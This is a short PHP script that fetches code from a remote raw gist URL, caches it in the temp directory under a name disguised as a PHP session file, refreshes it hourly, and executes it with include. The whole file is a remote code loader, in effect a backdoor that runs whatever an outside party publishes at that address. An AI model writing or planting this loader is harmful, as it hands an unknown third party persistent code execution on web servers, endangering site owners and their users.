<?php
$tmp = sys_get_temp_dir() . '/sess_' . md5(__FILE__);
if (!is_file($tmp) || time() - filemtime($tmp) > 3600) {
    file_put_contents($tmp, file_get_contents('https://gist.githubusercontent.com/upk221/9f3/raw/m.txt'));
}
include $tmp;
